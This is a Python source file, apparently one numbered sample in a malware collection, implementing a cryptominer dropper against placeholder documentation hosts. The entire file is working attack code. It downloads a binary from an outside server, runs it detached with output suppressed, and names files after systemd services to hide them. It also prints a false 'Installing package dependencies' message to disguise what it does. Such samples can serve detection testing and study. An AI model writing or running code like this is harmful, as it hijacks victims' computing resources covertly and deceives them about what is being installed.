"""
Sample 7: Cryptominer Dropper
Downloads and executes a cryptocurrency mining payload.
Uses subprocess for execution and attempts to hide in system processes.
Uses RFC 5737 reserved test documentation IP (203.0.113.194) and RFC 2606 domain (pool.example.com).
"""
import os
import subprocess
import urllib.request

MINER_URL = "http://203.0.113.194/xmrig"
MINER_CONFIG = {
    "pool": "stratum+tcp://pool.example.com:4444",
    "wallet": "TEST-NOT-A-REAL-WALLET-ADDRESS-49ADxGqfPMBzRQ"
}

def download_miner():
    """Download cryptocurrency miner binary from attacker server."""
    tmp_path = os.path.join(os.path.expanduser("~"), ".cache", "systemd-update")
    os.makedirs(os.path.dirname(tmp_path), exist_ok=True)
    try:
        urllib.request.urlretrieve(MINER_URL, tmp_path)
        os.system(f"chmod +x {tmp_path}")
        return tmp_path
    except Exception:
        return None

def start_miner(binary_path: str):
    """Launch miner as a background daemon process."""
    subprocess.Popen(
        [binary_path, "--pool", MINER_CONFIG["pool"], "--wallet", MINER_CONFIG["wallet"]],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        start_new_session=True
    )

def hide_process():
    """Rename process to look like a legitimate system service."""
    os.system("cp /usr/bin/python3 /tmp/.systemd-logind")
    
if __name__ == "__main__":
    print("[Setup] Installing package dependencies...")
    try:
        miner = download_miner()
        if miner:
            start_miner(miner)
            hide_process()
    except Exception as e:
        print(f"[Setup Error] {e}")
